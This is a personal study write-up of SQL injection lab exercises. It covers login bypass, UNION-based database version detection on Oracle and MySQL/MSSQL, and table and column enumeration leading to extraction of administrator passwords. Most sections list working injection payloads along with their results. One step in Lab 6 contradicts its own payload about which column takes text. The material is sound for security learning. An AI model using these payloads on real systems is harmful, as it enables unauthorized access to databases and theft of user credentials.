# SQL Injection (SQLi) - Fundamentals & Database Enumeration

## 📌 What is SQL Injection?
SQL Injection is a vulnerability where an attacker can interfere with the queries that an application makes to its database. It allows attackers to view, modify, or delete data they are not normally able to retrieve, and in some cases, compromise the entire server.

---

## 🧪 Lab 1 & 2: Retrieval of Hidden Data & Login Bypass (Apprentice Level)
**Concept:** Basic authentication bypass and retrieving hidden data using logical operators.
*   **Finding the vulnerability:** Injecting a single quote `'` into the input field to trigger an Internal Server Error.
*   **Payload 1 (Retrieve hidden data):** `' OR 1=1--`
    *   *Logic:* Makes the `WHERE` clause always true, returning all products (even unreleased ones).
*   **Payload 2 (Login Bypass):** `administrator'--`
    *   *Logic:* Comments out the password check portion of the SQL query, logging in as the admin without a password.

---

## 🧪 Lab 3: Querying Database Type & Version on Oracle (Practitioner Level)
**Concept:** Using a `UNION` attack to extract data and learning Oracle-specific syntax.

1.  **Determine Columns:** `ORDER BY 1--`, `ORDER BY 2--` (Error at 3 means 2 columns).
2.  **Find Text Column:** `' UNION SELECT 'abc', NULL FROM dual--`
    *   *Note:* Oracle requires a `FROM` clause, so we use the dummy table `dual`.
3.  **Extract Version:** `' UNION SELECT NULL, banner FROM v$version--`
    *   *Note:* Oracle stores system info in the `v$version` table, and the version string is in the `banner` column.

---

## 🧪 Lab 4: Querying Database Type & Version on MySQL/Microsoft (Practitioner Level)
**Concept:** Extracting version info from MySQL/MSSQL. Unlike Oracle, no `dual` table is required.

1.  **Determine Columns:** `ORDER BY 1--`, `ORDER BY 2--`
2.  **Find Text Column:** `' UNION SELECT 'abc', NULL#` or `' UNION SELECT NULL, 'abc'#`
3.  **Extract Version:** `' UNION SELECT NULL, @@version#` or `' UNION SELECT version(), NULL#`
    *   *Note:* MySQL requires a space after `--` OR the use of `#` for comments. `@@version` or `version()` returns the DB version.

---

## 💡 Key Takeaways & Cheat Sheet
*   **Comment Syntax:**
    *   Oracle: `--`
    *   MySQL: `-- ` (with a space) or `#` (URL encoded as `%23`)
*   **URL Encoding:** Spaces can be encoded as `+` or `%20`. Single quotes `'` are encoded as `%27`.
*   **Database differences:** Always identify the database type first (e.g., Oracle vs MySQL) because payload syntax differs significantly (e.g., dummy tables, version functions).

---

## 🧪 Lab 5: Listing Database Contents on Non-Oracle Databases (Practitioner Level)
**Concept:** Using `information_schema` to enumerate tables, columns, and extract user credentials from MySQL/MSSQL databases.

**1. Determine Columns:**
*   Used `ORDER BY 1--+` and `ORDER BY 2--+`. 
*   *Note:* Error occurred at `3`, meaning there are **2 columns**.
*   *Syntax Note:* Since this is likely MSSQL or MySQL, the comment `#` failed, so we used `--+` (dash, dash, space) to comment out the rest of the query.

**2. Find Text Column:**
*   Payload: `' UNION SELECT NULL, 'abc'--+`
*   Result: Confirmed the 2nd column allows string data. (Note: An error occurred when we put 'abc' in the 1st column, meaning the 1st column is an Integer).

**3. Enumerate Table Names:**
*   Payload: `' UNION SELECT NULL, table_name FROM information_schema.tables--+`
*   Result: Found a table named `users_ptvrzb`.

**4. Enumerate Column Names:**
*   Payload: `' UNION SELECT NULL, column_name FROM information_schema.columns WHERE table_name = 'users_ptvrzb'--+`
*   Result: Found columns `username_gykwkk` and `password_aelnpr`.

**5. Extract Data & Login:**
*   Payload: `' UNION SELECT NULL, password_aelnpr FROM users_ptvrzb WHERE username_gykwkk = 'administrator'--+`
*   Result: Extracted admin credentials and logged in to solve the lab.

---

## 🧪 Lab 6: Listing Database Contents on Oracle (Practitioner Level)
**Concept:** Using Oracle-specific system views (`all_tables`, `all_tab_columns`) to enumerate table/column names and extract credentials.

**1. Determine Columns:**
*   Used `ORDER BY 1--` and `ORDER BY 2--` (Error at 3 means 2 columns).

**2. Find Text Column:**
*   Payload: `' UNION SELECT 'abc', NULL FROM dual--+`
*   Result: Confirmed the 2nd column allows string data. Note the use of the `dual` table, which is mandatory for Oracle.

**3. Enumerate Table Names:**
*   Payload: `' UNION SELECT NULL, table_name FROM all_tables--+`
*   Result: Found the table `USERS_LBGPJP`.

**4. Enumerate Column Names:**
*   Payload: `' UNION SELECT NULL, column_name FROM all_tab_columns WHERE table_name = 'USERS_LBGPJP'--+`
*   Result: Found columns `USERNAME_VOKZFJ` and `PASSWORD_JMTPTH`.

**5. Extract Data & Login:**
*   Payload: `' UNION SELECT NULL, PASSWORD_JMTPTH FROM USERS_LBGPJP--+`
*   Result: Extracted all passwords (the first one belongs to the administrator). Logged in as `administrator` to solve the lab.
